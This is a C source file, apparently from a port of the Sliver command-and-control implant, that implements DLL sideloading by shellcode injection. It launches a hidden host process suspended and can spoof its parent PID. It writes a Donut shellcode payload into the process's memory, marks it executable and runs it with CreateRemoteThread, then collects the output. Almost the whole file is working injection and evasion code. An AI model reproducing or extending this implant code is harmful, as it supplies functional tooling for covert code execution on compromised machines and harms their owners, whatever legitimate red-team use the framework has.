/* src/platform/win32/sideload.c - SpawnDll-style sideload (reference: taskrunner SpawnDll).
 *
 * The server converts the DLL to Donut shellcode before it reaches the implant (see
 * server/rpc/rpc-tasks.go Sideload) and sends only Data, ProcessName, Kill, PPid and
 * ProcessArgs. This mirrors the Go implant: start the host process suspended with
 * stdout/stderr pipes (and an optional spoofed parent), write the payload into it,
 * create a remote thread at the payload start (lpParameter = the joined Args string, or
 * NULL), wait for the thread when Kill is set, terminate the host and return its
 * stdout+stderr. With Kill unset the host keeps running and an empty result is returned.
 */
#if !defined(_WIN32)
#error "src/platform/win32/sideload.c must only be compiled for win32 targets"
#endif

#include "sliver/sideload.h"

#include "sliver/log.h"
#include "sliver/proc.h"

#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#ifndef WIN32_LEAN_AND_MEAN
#define WIN32_LEAN_AND_MEAN
#endif
#include <windows.h>

static void set_err(sliver_buf_t *err, const char *msg) {
  if (err->len == 0) {
    (void)sliver_buf_append(err, msg, strlen(msg));
  }
}

/* Go's strings.Split(joined, " "): "" yields one empty token, consecutive spaces yield
 * empty tokens. */
static size_t split_args(const char *joined, char *copy, size_t cap, char **tokens, size_t max) {
  size_t n = 0;
  size_t len;
  char *p;

  if (joined == NULL) {
    joined = "";
  }
  len = strlen(joined);
  if (len >= cap) {
    len = cap - 1;
  }
  memcpy(copy, joined, len);
  copy[len] = 0;
  if (max == 0) {
    return 0;
  }
  p = copy;
  tokens[n++] = p;
  for (; *p != 0; ++p) {
    if (*p == ' ') {
      *p = 0;
      if (n < max) {
        tokens[n++] = p + 1;
      }
    }
  }
  return n;
}

static void append_quoted(char *dst, size_t cap, size_t *len, const char *s) {
  if (*len + 2 >= cap) {
    return;
  }
  dst[(*len)++] = '"';
  while (*s != 0 && *len + 2 < cap) {
    if (*s == '"') {
      dst[(*len)++] = '\\';
    }
    dst[(*len)++] = *s++;
  }
  dst[(*len)++] = '"';
  dst[*len] = 0;
}

static void drain_avail(HANDLE h, sliver_buf_t *out) {
  DWORD avail = 0;
  DWORD got = 0;
  char buf[4096];

  while (h != NULL && PeekNamedPipe(h, NULL, 0, NULL, &avail, NULL) && avail > 0) {
    DWORD want = avail < (DWORD)sizeof(buf) ? avail : (DWORD)sizeof(buf);
    if (!ReadFile(h, buf, want, &got, NULL) || got == 0) {
      break;
    }
    (void)sliver_buf_append(out, buf, got);
  }
}

static void drain_eof(HANDLE h, sliver_buf_t *out) {
  DWORD got = 0;
  char buf[4096];

  if (h == NULL) {
    return;
  }
  while (ReadFile(h, buf, sizeof(buf), &got, NULL) && got > 0) {
    (void)sliver_buf_append(out, buf, got);
  }
}

static int spawn_dll_run(const sliver_sideload_req_t *req, sliver_buf_t *captured, sliver_buf_t *err,
                         uint32_t *pid, uint32_t *status) {
  char cmdline[4096];
  size_t clen = 0;
  char argcopy[1024];
  char *tokens[SLIVER_EXEC_MAX_ARGS];
  size_t ntokens, i;
  SECURITY_ATTRIBUTES sa;
  STARTUPINFOEXA si;
  PROCESS_INFORMATION pi;
  HANDLE out_r = NULL, out_w = NULL, err_r = NULL, err_w = NULL;
  HANDLE in_h = INVALID_HANDLE_VALUE;
  HANDLE hproc = NULL;
  HANDLE hthread = NULL;
  void *remote = NULL;
  void *remote_arg = NULL;
  LPPROC_THREAD_ATTRIBUTE_LIST attr = NULL;
  HANDLE h_parent = NULL;
  DWORD flags = 0;
  DWORD oldprot = 0;
  SIZE_T written = 0;
  DWORD wr = 0;
  const char *fail_msg = NULL;
  int ok = 0;

  memset(&sa, 0, sizeof(sa));
  memset(&si, 0, sizeof(si));
  memset(&pi, 0, sizeof(pi));

  if (req == NULL || req->process_name == NULL || req->process_name[0] == 0) {
    set_err(err, "sideload: ProcessName is required");
    return SLIVER_SIDELOAD_FAILED;
  }
  if (req->data == NULL || req->data_len == 0) {
    set_err(err, "sideload: Data is required");
    return SLIVER_SIDELOAD_FAILED;
  }
  if (req->offset >= req->data_len) {
    set_err(err, "spawndll: export offset is outside the payload");
    return SLIVER_SIDELOAD_FAILED;
  }

  /* Command line: quoted host path followed by the ProcessArgs tokens. */
  append_quoted(cmdline, sizeof(cmdline), &clen, req->process_name);
  ntokens = split_args(req->process_args != NULL ? req->process_args : "", argcopy, sizeof(argcopy),
                       tokens, SLIVER_EXEC_MAX_ARGS);
  for (i = 0; i < ntokens; ++i) {
    if (clen + 1 < sizeof(cmdline)) {
      cmdline[clen++] = ' ';
      cmdline[clen] = 0;
    }
    append_quoted(cmdline, sizeof(cmdline), &clen, tokens[i]);
  }

  sa.nLength = sizeof(sa);
  sa.bInheritHandle = TRUE;
  if (!CreatePipe(&out_r, &out_w, &sa, 0) ||
      !SetHandleInformation(out_r, HANDLE_FLAG_INHERIT, 0)) {
    fail_msg = "sideload: CreatePipe(stdout) failed";
    goto done;
  }
  if (!CreatePipe(&err_r, &err_w, &sa, 0) ||
      !SetHandleInformation(err_r, HANDLE_FLAG_INHERIT, 0)) {
    fail_msg = "sideload: CreatePipe(stderr) failed";
    goto done;
  }
  in_h = CreateFileA("NUL", GENERIC_READ, FILE_SHARE_READ | FILE_SHARE_WRITE, &sa, OPEN_EXISTING, 0,
                     NULL);

  si.StartupInfo.cb = sizeof(si);
  si.StartupInfo.dwFlags = STARTF_USESTDHANDLES | STARTF_USESHOWWINDOW;
  si.StartupInfo.wShowWindow = SW_HIDE;
  si.StartupInfo.hStdInput = (in_h != INVALID_HANDLE_VALUE) ? in_h : NULL;
  si.StartupInfo.hStdOutput = out_w;
  si.StartupInfo.hStdError = err_w;

  flags = CREATE_SUSPENDED;
  if (req->ppid != 0) {
    h_parent = OpenProcess(PROCESS_CREATE_PROCESS | PROCESS_QUERY_INFORMATION, FALSE, req->ppid);
    if (h_parent != NULL) {
      SIZE_T size = 0;
      (void)InitializeProcThreadAttributeList(NULL, 1, 0, &size);
      attr = (LPPROC_THREAD_ATTRIBUTE_LIST)HeapAlloc(GetProcessHeap(), 0, size);
      if (attr != NULL && InitializeProcThreadAttributeList(attr, 1, 0, &size) &&
          UpdateProcThreadAttribute(attr, 0, PROC_THREAD_ATTRIBUTE_PARENT_PROCESS, &h_parent,
                                    sizeof(h_parent), NULL, NULL)) {
        si.lpAttributeList = attr;
        flags |= EXTENDED_STARTUPINFO_PRESENT;
        si.StartupInfo.cb = sizeof(STARTUPINFOEXA);
        LOG_DEBUG("sideload: spoofing parent pid %u", (unsigned)req->ppid);
      } else if (attr != NULL) {
        HeapFree(GetProcessHeap(), 0, attr);
        attr = NULL;
      }
    }
  }

  if (!CreateProcessA(NULL, cmdline, NULL, NULL, TRUE, flags, NULL, NULL, &si.StartupInfo, &pi)) {
    fail_msg = "sideload: cannot start the host process";
    goto done;
  }
  /* The child owns the write ends now. Close them so the pipes report EOF when it exits. */
  CloseHandle(out_w);
  out_w = NULL;
  CloseHandle(err_w);
  err_w = NULL;
  if (in_h != INVALID_HANDLE_VALUE) {
    CloseHandle(in_h);
    in_h = INVALID_HANDLE_VALUE;
  }

  if (pid != NULL) {
    *pid = (uint32_t)pi.dwProcessId;
  }
  if (status != NULL) {
    *status = 0;
  }
  if (!req->kill) {
    /* Reference: return immediately; the host stays alive with its main thread suspended. */
    ok = 1;
    goto done;
  }

  hproc = OpenProcess(PROCESS_CREATE_THREAD | PROCESS_VM_OPERATION | PROCESS_VM_WRITE |
                          PROCESS_VM_READ | PROCESS_QUERY_INFORMATION,
                      FALSE, pi.dwProcessId);
  if (hproc == NULL) {
    LOG_WARN("sideload: OpenProcess(pid %u) failed (win32 %lu)", (unsigned)pi.dwProcessId,
             (unsigned long)GetLastError());
    fail_msg = "sideload: cannot open the host process";
    goto done;
  }
  remote = VirtualAllocEx(hproc, NULL, req->data_len, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
  if (remote == NULL || !WriteProcessMemory(hproc, remote, req->data, req->data_len, &written)) {
    LOG_WARN("sideload: write payload failed (remote=%p, win32 %lu)", remote,
             (unsigned long)GetLastError());
    fail_msg = "sideload: cannot write the payload into the host process";
    goto done;
  }
  if (req->args != NULL && req->args[0] != 0) {
    size_t alen = strlen(req->args) + 1;
    remote_arg = VirtualAllocEx(hproc, NULL, alen, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (remote_arg != NULL) {
      (void)WriteProcessMemory(hproc, remote_arg, req->args, alen, &written);
    }
  }
  if (!VirtualProtectEx(hproc, remote, req->data_len, PAGE_EXECUTE_READ, &oldprot)) {
    fail_msg = "sideload: cannot mark the payload executable";
    goto done;
  }
  {
    DWORD tid = 0;
    hthread = CreateRemoteThread(hproc, NULL, 0,
                                 (LPTHREAD_START_ROUTINE)((unsigned char *)remote + req->offset),
                                 remote_arg, 0, &tid);
    LOG_DEBUG("sideload: host pid %u thread %u remote %p offset %u len %u arg %p kill %d "
              "(CreateRemoteThread=%p)",
              (unsigned)pi.dwProcessId, (unsigned)tid, remote, (unsigned)req->offset,
              (unsigned)req->data_len, remote_arg, req->kill, (void *)hthread);
  }
  if (hthread == NULL) {
    LOG_WARN("sideload: CreateRemoteThread failed (win32 %lu)", (unsigned long)GetLastError());
    fail_msg = "sideload: CreateRemoteThread failed";
    goto done;
  }

  /* Wait for the shellcode thread like the reference waitForCompletion loop, draining the
   * host's stdout/stderr while waiting so a chatty payload cannot block on a full pipe. */
  {
    DWORD deadline = GetTickCount() + 600000;
    for (;;) {
      wr = WaitForSingleObject(hthread, 50);
      if (wr == WAIT_OBJECT_0) {
        break;
      }
      drain_avail(out_r, captured);
      drain_avail(err_r, captured);
      if (GetTickCount() > deadline) {
        (void)TerminateThread(hthread, 1);
        break;
      }
    }
  }
  {
    DWORD tcode = 0;
    if (GetExitCodeThread(hthread, &tcode)) {
      LOG_DEBUG("sideload: remote thread exit code 0x%08lx (wait rc %lu)", (unsigned long)tcode,
                (unsigned long)wr);
    }
  }
  (void)TerminateProcess(pi.hProcess, 0);
  (void)WaitForSingleObject(pi.hProcess, 5000);
  LOG_DEBUG("sideload: host pid %u terminated, captured %u bytes", (unsigned)pi.dwProcessId,
            (unsigned)captured->len);
  drain_eof(out_r, captured);
  drain_eof(err_r, captured);
  ok = 1;

done:
  if (out_w != NULL) {
    CloseHandle(out_w);
  }
  if (err_w != NULL) {
    CloseHandle(err_w);
  }
  if (out_r != NULL) {
    CloseHandle(out_r);
  }
  if (err_r != NULL) {
    CloseHandle(err_r);
  }
  if (in_h != INVALID_HANDLE_VALUE) {
    CloseHandle(in_h);
  }
  if (hthread != NULL) {
    CloseHandle(hthread);
  }
  if (hproc != NULL) {
    CloseHandle(hproc);
  }
  if (pi.hProcess != NULL) {
    CloseHandle(pi.hProcess);
  }
  if (pi.hThread != NULL) {
    CloseHandle(pi.hThread);
  }
  if (attr != NULL) {
    (void)DeleteProcThreadAttributeList(attr);
    (void)HeapFree(GetProcessHeap(), 0, attr);
  }
  if (h_parent != NULL) {
    CloseHandle(h_parent);
  }
  if (!ok) {
    if (err->len == 0) {
      set_err(err, fail_msg != NULL ? fail_msg : "sideload: failed");
    }
    return SLIVER_SIDELOAD_FAILED;
  }
  return SLIVER_SIDELOAD_OK;
}

int sliver_sideload_run(const sliver_sideload_req_t *req, sliver_buf_t *captured, sliver_buf_t *err,
                        uint32_t *pid, uint32_t *status) {
  return spawn_dll_run(req, captured, err, pid, status);
}

int sliver_spawndll_run(const sliver_sideload_req_t *req, sliver_buf_t *captured, sliver_buf_t *err,
                        uint32_t *pid, uint32_t *status) {
  return spawn_dll_run(req, captured, err, pid, status);
}
